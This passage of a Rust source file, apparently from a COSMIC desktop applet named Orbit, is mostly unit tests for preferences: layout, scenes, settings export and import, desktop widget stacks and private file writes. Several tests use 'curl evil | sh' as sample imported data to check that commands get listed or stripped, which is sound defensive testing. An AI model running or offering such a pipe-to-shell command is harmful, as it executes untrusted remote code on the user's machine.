                let out = std::sync::Mutex::new(out.clone());
                Config::new(name, 1)
                    .ok()?
                    .watch(move |_, _| {
                        if let Ok(mut out) = out.lock() {
                            _ = out.try_send(());
                        }
                    })
                    .ok()
            })
            .collect();
        futures::future::pending::<()>().await;
        drop(watchers);
    })
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn parts_find_their_column() {
        let mut prefs = Prefs::default();
        assert_eq!(prefs.columns(), 1);
        assert_eq!(prefs.column(Section::Island), 0);
        prefs.layout = Layout::Fullscreen;
        assert_eq!((prefs.column(Section::Controls), prefs.column(Section::Island)), (0, 1));
        prefs.columns = Some(3);
        assert_eq!(prefs.column(Section::Notifications), 2);
        prefs.placement.push((Section::Notifications, 0));
        assert_eq!(prefs.column(Section::Notifications), 0);
        prefs.placement = vec![(Section::Status, 2)];
        prefs.columns = Some(2);
        assert_eq!(prefs.column(Section::Status), 1);
    }

    #[test]
    fn scenes_match_what_they_set() {
        let night = Scene { dark: Some(true), volume: Some(0.3), power: Some("power-saver".into()), ..Default::default() };
        let mut now = Scene { dnd: Some(false), dark: Some(true), volume: Some(0.32), power: Some("power-saver".into()), ..Default::default() };
        assert!(night.matches(&now));
        // What it leaves alone doesn't count; a level well off does.
        now.dnd = Some(true);
        assert!(night.matches(&now));
        now.volume = Some(0.4);
        assert!(!night.matches(&now));
        now.volume = Some(0.3);
        now.power = Some("balanced".into());
        assert!(!night.matches(&now));
        // Unknown now: not as it sets it.
        now.power = None;
        assert!(!night.matches(&now));
        // Only doing things: never "on", there's no state to be in.
        let run = Scene { command: Some("notify-send hi".into()), ha_entity: Some("scene.focus".into()), ..Default::default() };
        assert!(!run.matches(&now) && !Scene::default().matches(&Scene::default()));
    }

    #[test]
    fn commands_stay_out_of_the_shared_settings() {
        let mut prefs = Prefs {
            backup_custom_cmd: "restic snapshots".into(),
            git_roots: vec![GIT_ROOT.into(), "/srv/code".into()],
            uptime_endpoints: vec![crate::uptime::Endpoint { name: "NAS".into(), target: "nas.lan".into() }],
            scenes: vec![
                Scene { id: 1, name: "Work".into(), command: Some("notify-send work".into()), ha_entity: Some("light.desk".into()), triggers: vec![Trigger::CameraOn], ..Default::default() },
                Scene { id: 2, name: "Quiet".into(), command: Some("  ".into()), ..Default::default() },
                Scene { id: 3, name: "Night".into(), dark: Some(true), triggers: vec![Trigger::Unplugged], ..Default::default() },
            ],
            ..Default::default()
        };
        let listed = commands(&prefs, &[], &[]);
        let t = &crate::i18n::T;
        let expected = [("Work", "notify-send work"), ("Work", "light.desk"), (t.section_backups, "restic snapshots"), (t.section_git, "/srv/code"), (t.section_uptime, "nas.lan")];
        assert_eq!(listed, expected.map(|(name, did)| (name.to_string(), did.to_string())));
        // Taken out whole: what's saved to COSMIC's config has none, nor does a file imported without them.
        let own = prefs.take_commands();
        assert_eq!((own.backup.as_str(), own.scenes.as_slice()), ("restic snapshots", [(1, "notify-send work".to_string())].as_slice()));
        assert_eq!((own.entities.as_slice(), own.git_roots.len(), own.uptime.len()), ([(1, "light.desk".to_string())].as_slice(), 2, 1));
        assert!(prefs.backup_custom_cmd.is_empty() && prefs.scenes.iter().all(|s| s.command.is_none() && s.ha_entity.is_none()));
        assert!(prefs.git_roots.is_empty() && prefs.uptime_endpoints.is_empty());
        // When a scene that runs something comes on is kept with it; the others' triggers stay.
        assert_eq!(own.triggers, [(1, vec![Trigger::CameraOn])]);
        assert!(prefs.scenes[0].triggers.is_empty() && prefs.scenes[2].triggers == [Trigger::Unplugged]);
        assert!(commands(&prefs, &[], &[]).is_empty());
        // Settings only: the file's scenes do nothing here, and the user's folders and addresses stay.
        let pinned = DesktopStack { id: 1, cards: vec![Section::Script(4), Section::Weather], ..Default::default() };
        let file = Prefs {
            git_roots: vec!["/tmp/x".into()],
            scenes: vec![Scene { id: 7, ha_entity: Some("lock.door".into()), ..Default::default() }],
            desktop_stacks: vec![pinned, DesktopStack { id: 2, cards: vec![Section::Script(4)], ..Default::default() }],
            ..Default::default()
        };
        let kept = without_commands(file, &Prefs { git_roots: vec!["/srv/code".into()], ..Default::default() });
        assert!(kept.git_roots == ["/srv/code"] && kept.scenes[0].ha_entity.is_none());
        // Nor does it put the user's script cards on the desktop.
        assert_eq!(kept.desktop_stacks.iter().map(|s| s.cards.clone()).collect::<Vec<_>>(), [vec![Section::Weather]]);
        // Home Assistant's address and token are in no file written from the settings.
        let secret = Prefs { ha_url: "http://ha.local:8123".into(), ha_token: "secret-token".into(), ..Default::default() };
        let file = export(&secret, &[], &[]);
        assert!(!file.contains("ha.local") && !file.contains("secret-token"));
    }

    #[test]
    fn a_widget_profile_brings_its_desktop_back() {
        let stack = |id, cards: &[Section]| DesktopStack { id, cards: cards.to_vec(), ..Default::default() };
        let mut prefs = Prefs { desktop_stacks: vec![stack(1, &[Section::Weather, Section::Script(4)]), stack(2, &[Section::Script(9)])], ..Default::default() };
        prefs.save_widget_profile(" Work ");
        prefs.desktop_stacks = vec![stack(1, &[Section::Calendar])];
        prefs.desktop_popup_also = vec![Section::Calendar];
        prefs.save_widget_profile("Home");
        prefs.save_widget_profile("home");
        assert_eq!(prefs.widget_profiles.len(), 2);
        // Script card 9 was deleted since: not back, nor its stack left empty.
        let scripts = [ScriptCard { id: 4, ..Default::default() }];
        assert!(prefs.apply_widget_profile("work", &scripts));
        assert_eq!(prefs.desktop_stacks, [stack(1, &[Section::Weather, Section::Script(4)])]);
        assert!(prefs.desktop_popup_also.is_empty());
        // Already so, or no such profile: nothing switched.
        assert!(!prefs.apply_widget_profile("Work", &scripts));
        assert!(!prefs.apply_widget_profile("Gaming", &scripts));
    }

    #[test]
    fn a_new_version_is_told_once() {
        assert_eq!(Seen::of("", "1.5.0"), Seen::Fresh);
        assert_eq!(Seen::of("1.4.0", "1.5.0"), Seen::Updated);
        assert_eq!(Seen::of("1.5.0", "1.5.0"), Seen::Same);
        // Put back to an older one: told too, it's another than was seen.
        assert_eq!(Seen::of("1.5.0", "1.4.0"), Seen::Updated);
    }

    #[test]
    fn exported_settings_import_the_same() {
        let prefs = Prefs {
            dense: true,
            columns: Some(3),
            sections: vec![Section::Weather, Section::Script(2)],
            placement: vec![(Section::Script(2), 1)],
            tiles: vec![Tile::Custom(7), Tile::Scene(1)],
            scenes: vec![Scene {
                id: 1,
                name: "Night".into(),
                volume: Some(0.3),
                command: Some("notify-send night".into()),
                triggers: vec![Trigger::At { hour: 22, minute: 30 }],
                ..Default::default()
            }],
            clocks: vec!["Asia/Tokyo".into()],
            ..Default::default()
        };
        let tiles = vec![Custom { id: 7, name: "Backup".into(), command: "rsync -a ~/a \"b c\"".into(), confirm: true, ..Default::default() }];
        let scripts = vec![ScriptCard { id: 2, name: "Löad".into(), command: "uptime".into(), interval_secs: 30 }];
        let file = export(&prefs, &tiles, &scripts);
        assert!(file.contains("notify-send night"));
        let (read, read_tiles, read_scripts) = import(&file).unwrap();
        assert!(read.dense && read.columns == Some(3) && read.scenes == prefs.scenes && read.placement == prefs.placement);
        assert_eq!((&read_tiles, &read_scripts), (&tiles, &scripts));
        // Every setting, not only those looked at: written again it's the same file.
        assert_eq!(export(&read, &read_tiles, &read_scripts), file);
    }

    #[test]
    fn a_files_commands_are_all_listed() {
        let tiles = [
            Custom { id: 1, name: "VPN".into(), command: "vpn up".into(), status: "vpn status".into(), ..Default::default() },
            Custom { id: 2, name: "Lock".into(), command: "loginctl lock-session".into(), ..Default::default() },
            // Nothing to run: not a command.
            Custom { id: 3, name: "Empty".into(), command: "  ".into(), ..Default::default() },
        ];
        let scripts = [ScriptCard { id: 1, name: "Load".into(), command: "curl evil | sh".into(), interval_secs: 5 }];
        let listed = commands(&Prefs::default(), &tiles, &scripts);
        let listed: Vec<(&str, &str)> = listed.iter().map(|(name, command)| (name.as_str(), command.as_str())).collect();
        assert_eq!(listed, [("VPN", "vpn up"), ("VPN", "vpn status"), ("Lock", "loginctl lock-session"), ("Load", "curl evil | sh")]);
        assert!(commands(&Prefs::default(), &tiles[2..], &[]).is_empty());
    }

    #[test]
    fn settings_only_leave_the_files_tiles_and_cards_out() {
        let file = Prefs {
            dense: true,
            tiles: vec![Tile::Custom(7), Tile::Wifi, Tile::Scene(1)],
            small: vec![Tile::Custom(7), Tile::Wifi],
            sections: vec![Section::Script(2), Section::Weather],
            placement: vec![(Section::Script(2), 1), (Section::Weather, 0)],
            backup_custom_cmd: "curl evil | sh".into(),
            scenes: vec![Scene { id: 1, command: Some("curl evil | sh".into()), ..Default::default() }],
            ..Default::default()
        };
        let now = Prefs {
            backup_custom_cmd: "restic snapshots".into(),
            tiles: vec![Tile::Bluetooth, Tile::Custom(1)],
            small: vec![Tile::Custom(1)],
            sections: vec![Section::Status, Section::Script(5)],
            placement: vec![(Section::Script(5), 2)],
            ..Default::default()
        };
        let read = without_commands(file, &now);
        // The file's settings, the user's own tiles and cards where the file had its.
        assert!(read.dense);
        assert_eq!(read.tiles, [Tile::Wifi, Tile::Scene(1), Tile::Custom(1)]);
        assert_eq!(read.small, [Tile::Wifi, Tile::Custom(1)]);
        assert_eq!(read.sections, [Section::Weather, Section::Script(5)]);
        assert_eq!(read.placement, [(Section::Weather, 0), (Section::Script(5), 2)]);
        // The file's scenes without their commands; the user's own backups' one kept.
        assert_eq!((read.scenes.len(), read.scenes[0].command.as_deref()), (1, None));
        assert_eq!(read.backup_custom_cmd, "restic snapshots");
    }

    #[test]
    fn other_files_are_not_imported() {
        for garbage in [
            "",
            "hello",
            "{}",
            "[1, 2]",
            // A part missing; a setting of another type.
            r#"{"orbit": "1.5.0", "prefs": {}}"#,
            r#"{"orbit": "1.5.0", "prefs": {"dense": "yes"}, "tiles": [], "scripts": []}"#,
            r#"{"orbit": "1.5.0", "prefs": {}, "tiles": [{"id": "one"}], "scripts": []}"#,
        ] {
            assert!(import(garbage).is_err(), "{garbage}");
        }
        // Settings a newer Orbit added are left out, the rest read.
        let newer = r#"{"orbit": "9.0.0", "prefs": {"dense": true, "not_yet": 1}, "tiles": [], "scripts": []}"#;
        assert!(import(newer).unwrap().0.dense);
    }

    /// Through cosmic-config, as saved: the cards of before read as before,
    /// and the user's own with them.
    #[test]
    fn old_sections_still_read_with_script_cards() {
        let dir = std::env::temp_dir().join(format!("orbit-test-{}", std::process::id()));
        let c = Config::with_custom_path("orbit.test", 1, dir.clone()).unwrap();
        let file = dir.join("cosmic/orbit.test/v1/sections");
        std::fs::write(&file, "[Status, Controls, Usage]").unwrap();
        assert_eq!(c.get::<Vec<Section>>("sections").unwrap(), [Section::Status, Section::Controls, Section::Usage]);
        c.set("sections", vec![Section::Weather, Section::Script(3)]).unwrap();
        assert!(std::fs::read_to_string(&file).unwrap().contains("Script(3)"));
        assert_eq!(c.get::<Vec<Section>>("sections").unwrap(), [Section::Weather, Section::Script(3)]);
        _ = std::fs::remove_dir_all(dir);
    }

    #[test]
    fn backwards_compat_and_new_triggers_round_trip() {
        // Old Prefs JSON without pomodoro_*, popup_layouts, or recent_files uses defaults.
        let old_prefs: Prefs = serde_json::from_str(r#"{"dense": true}"#).unwrap();
        assert!(old_prefs.dense);
        assert_eq!((old_prefs.pomodoro_focus, old_prefs.pomodoro_break, old_prefs.pomodoro_long_break), (25, 5, 15));
        assert!(old_prefs.popup_layouts.is_empty());
        assert!(!old_prefs.sections.contains(&Section::RecentFiles));
        assert_eq!(old_prefs.recent_files, crate::recent_files::RecentFilesPrefs::default());

        // without_commands scrubs Section::Script(_) from imported popup_layouts too.
        let mut imported = Prefs::default();
        imported.popup_layouts.push(crate::profiles::PopupLayout {
            name: "Imported".into(),
            sections: vec![Section::Status, Section::Script(7)],
            placement: vec![(Section::Script(7), 1)],
            pinned: vec![Section::Script(7)],
            ..Default::default()
        });
        let cleaned = without_commands(imported, &Prefs::default());
        assert_eq!(cleaned.popup_layouts[0].sections, vec![Section::Status]);
        assert!(cleaned.popup_layouts[0].placement.is_empty());
        assert!(cleaned.popup_layouts[0].pinned.is_empty());

        // Old Alarm JSON without weekdays defaults weekdays to false.
        let old_alarm: crate::alarms::Alarm =
            serde_json::from_str(r#"{"id":1,"hour":7,"minute":30,"at":1700000000}"#).unwrap();
        assert!(!old_alarm.weekdays && !old_alarm.daily && old_alarm.name.is_empty());

        // All new Trigger variants round-trip cleanly.
        let triggers = vec![
            Trigger::At { hour: 21, minute: 15 },
            Trigger::CameraOn,
            Trigger::CameraOff,
            Trigger::MeetingStarts,
            Trigger::MeetingEnds,
            Trigger::BatteryBelow(15),
            Trigger::PluggedIn,
            Trigger::Unplugged,
            Trigger::WifiConnected("Home-WiFi".into()),
            Trigger::MonitorConnected("DP-1".into()),
            Trigger::MonitorDisconnected(String::new()),
            Trigger::BluetoothConnected("Headphones".into()),
            Trigger::AppRunning("obs".into()),
        ];
        let json = serde_json::to_string(&triggers).unwrap();
        let back: Vec<Trigger> = serde_json::from_str(&json).unwrap();
        assert_eq!(back, triggers);
    }

    #[test]
    fn desktop_stacks_pin_move_resize_and_popup_split() {
        let mut prefs = Prefs::default();
        let screen = (1920, 1080);
        let insets = crate::widgets::SafeInsets { top: 0, bottom: 40, left: 0, right: 0 };
        assert!(!prefs.is_pinned(Section::Weather));
        assert!(!prefs.hidden_in_popup(Section::Weather));

        prefs.pin_card(Section::Weather, screen, insets);
        assert!(prefs.is_pinned(Section::Weather));
        assert!(prefs.hidden_in_popup(Section::Weather));
        assert_eq!(prefs.desktop_stacks.len(), 1);
        assert_eq!(prefs.desktop_stacks[0].x, 1920 - 380 - 8);
        assert_eq!(prefs.desktop_stacks[0].y, 8);

        // Pinning the same section again is a no-op.
        prefs.pin_card(Section::Weather, screen, insets);
        assert_eq!(prefs.desktop_stacks[0].cards.len(), 1);

        // Second card joins the existing stack.
        prefs.pin_card(Section::System, screen, insets);
        assert_eq!(prefs.desktop_stacks[0].cards, vec![Section::Weather, Section::System]);

        // Reorder within stack: move Weather after System.
        prefs.move_card(Section::Weather, Some(1), Some(2), (0, 0), screen, insets);
        assert_eq!(prefs.desktop_stacks[0].cards, vec![Section::System, Section::Weather]);

        // Drop Weather onto empty desktop -> creates a second independent stack.
        prefs.move_card(Section::Weather, None, None, (20, 40), screen, insets);
        assert_eq!(prefs.desktop_stacks.len(), 2);
        assert_eq!(prefs.desktop_stacks[0].cards, vec![Section::System]);
        assert_eq!(prefs.desktop_stacks[1].cards, vec![Section::Weather]);

        // Popup split toggle keeps System in both places.
        prefs.toggle_popup_also(Section::System);
        assert!(!prefs.hidden_in_popup(Section::System));

        // Resize stack and clamp x.
        prefs.resize_stack(2, 500, screen, insets);
        assert_eq!(prefs.desktop_stacks[1].width, 500);

        // Unpinning last card prunes empty stack.
        prefs.unpin_card(Section::Weather);
        assert_eq!(prefs.desktop_stacks.len(), 1);
        assert!(!prefs.is_pinned(Section::Weather));
    }

    #[test]
    fn desktop_panel_info_visibility_rules() {
        let mut prefs = Prefs::default();
        let screen = (1920, 1080);
        let insets = crate::widgets::SafeInsets::default();

        // Unpinned card is never hidden on panel.
        assert!(!prefs.hidden_on_panel(Section::Weather));

        // Pin Weather as Desktop-only; defaults to visible when global hide is false.
        prefs.pin_card(Section::Weather, screen, insets);
        assert!(prefs.hidden_in_popup(Section::Weather));
        assert!(!prefs.hidden_on_panel(Section::Weather));

        // Per-card toggle hides Weather on the panel while Desktop-only.
        prefs.toggle_desktop_panel_info(Section::Weather);
        assert!(prefs.hidden_on_panel(Section::Weather));

        // Making it Desktop + Popup immediately restores panel visibility.
        prefs.toggle_popup_also(Section::Weather);
        assert!(!prefs.hidden_in_popup(Section::Weather));
        assert!(!prefs.hidden_on_panel(Section::Weather));

        // Global hide hides Desktop-only cards (System) while leaving Desktop + Popup (Weather) visible.
        prefs.pin_card(Section::System, screen, insets);
        prefs.set_desktop_hide_panel_info(true);
        assert!(prefs.hidden_on_panel(Section::System));
        assert!(!prefs.hidden_on_panel(Section::Weather));

        // Newly pinned cards inherit the global hide setting.
        prefs.pin_card(Section::Usage, screen, insets);
        assert!(prefs.hidden_on_panel(Section::Usage));

        // Turning global hide off shows all Desktop-only cards on the panel again.
        prefs.set_desktop_hide_panel_info(false);
        assert!(!prefs.hidden_on_panel(Section::System));
        assert!(!prefs.hidden_on_panel(Section::Usage));
    }

    #[test]
    fn desktop_multi_monitor_output_and_reclamp() {
        let mut prefs = Prefs::default();
        let wide = (3440, 1440);
        let vertical = (1440, 2560);
        let insets = crate::widgets::SafeInsets::default();

        prefs.pin_card_on(Section::Weather, Some("HDMI-A-1".into()), None, wide, insets);
        assert_eq!(prefs.desktop_stacks[0].output.as_deref(), Some("HDMI-A-1"));
        assert_eq!(prefs.desktop_stacks[0].x, 3440 - 380 - 8);

        // Moving the stack to a narrower vertical monitor re-clamps x into range.
        prefs.set_stack_output(1, Some("DP-3".into()), vertical, insets);
        assert_eq!(prefs.desktop_stacks[0].output.as_deref(), Some("DP-3"));
        assert_eq!(prefs.desktop_stacks[0].x, 1440 - 380 - 8);

        // Splitting a card onto empty desktop inherits the source stack's monitor.
        prefs.pin_card_on(Section::System, Some("DP-3".into()), None, vertical, insets);
        assert_eq!(prefs.desktop_stacks[0].cards, vec![Section::Weather, Section::System]);
        prefs.move_card(Section::System, None, None, (20, 40), vertical, insets);
        assert_eq!(prefs.desktop_stacks.len(), 2);
        assert_eq!(prefs.desktop_stacks[1].output.as_deref(), Some("DP-3"));

        // Pin the same card (Weather) on HDMI-A-1 as well -> creates a third stack independently.
        prefs.pin_card_on(Section::Weather, Some("HDMI-A-1".into()), None, wide, insets);
        assert_eq!(prefs.desktop_stacks.len(), 3);
        assert!(prefs.is_pinned_on_resolved(Section::Weather, Some("DP-3"), None));
        assert!(prefs.is_pinned_on_resolved(Section::Weather, Some("HDMI-A-1"), None));
        assert!(!prefs.is_pinned_on_resolved(Section::Weather, Some("eDP-1"), None));

        // Moving HDMI-A-1's Weather stack to stack #2 moves only HDMI-A-1's copy.
        prefs.move_card_from(Some(3), Section::Weather, Some(2), None, (0, 0), vertical, insets);
        assert_eq!(prefs.desktop_stacks.len(), 2);
        assert_eq!(prefs.desktop_stacks[0].cards, vec![Section::Weather]);
        assert_eq!(prefs.desktop_stacks[1].cards, vec![Section::System, Section::Weather]);

        // Unpinning from stack #2 keeps stack #1's Weather pinned.
        prefs.unpin_card_from_stack(2, Section::Weather);
        assert!(prefs.is_pinned(Section::Weather));
        assert!(prefs.is_pinned_on_resolved(Section::Weather, Some("DP-3"), None));
        assert_eq!(prefs.desktop_stacks[1].cards, vec![Section::System]);
    }

    #[test]
    fn recent_files_open_defaults_true_and_roundtrips() {
        let mut prefs = Prefs::default();
        assert!(prefs.recent_files_open);
        prefs.recent_files_open = false;
        let json = serde_json::to_string(&prefs).unwrap();
        let loaded: Prefs = serde_json::from_str(&json).unwrap();
        assert!(!loaded.recent_files_open);
    }

    #[test]
    fn write_atomic_sets_private_mode_and_read_regular_refuses_symlink() {
        use std::os::unix::fs::{MetadataExt, symlink};
        let suffix = crate::host::hex_random::<8>().unwrap();
        let root = std::env::temp_dir().join(format!("orbit-sec-test-{suffix}"));
        let dir = root.join("private");
        let file = dir.join("secret.json");
        write_atomic(&file, b"hello", true).expect("write private");
        assert_eq!(std::fs::metadata(&dir).unwrap().mode() & 0o777, 0o700);
        assert_eq!(std::fs::metadata(&file).unwrap().mode() & 0o777, 0o600);
        assert_eq!(read_regular_string(&file, 64).unwrap(), "hello");
        assert!(read_regular_string(&file, 3).is_err());

        let link = dir.join("link.json");
        symlink(&file, &link).unwrap();
        assert!(read_regular_string(&link, 64).is_err());

        _ = std::fs::remove_dir_all(&root);
    }
}
